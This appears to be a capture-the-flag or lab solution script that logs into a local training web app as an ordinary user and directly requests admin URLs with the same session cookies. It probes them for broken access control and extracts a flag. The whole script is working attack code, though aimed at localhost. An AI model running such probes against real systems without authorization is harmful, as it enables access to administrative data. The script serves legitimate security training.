#!/usr/bin/env bash
# 25 Broken access control from a Kali terminal: log in as a normal user, request admin paths directly with the same cookie jar.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; J=/tmp/wk/w25.jar; rm -f $J
curl -s -c $J -b $J -X POST -d user=player $T/bac/register >/dev/null
for p in /bac/admin /bac/admin/users /bac/admin/report; do
  printf '%-20s %s\n' "$p" "$(curl -s -b $J -o /tmp/wk/w25.$$ -w '%{http_code}' $T$p) $(head -c 90 /tmp/wk/w25.$$)"
  cat /tmp/wk/w25.$$ >> /tmp/wk/w25.all
done
echo "[*] without a session: $(curl -s -o /dev/null -w '%{http_code}' $T/bac/admin/report)"
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w25.all | head -1)"; rm -f /tmp/wk/w25.all /tmp/wk/w25.$$
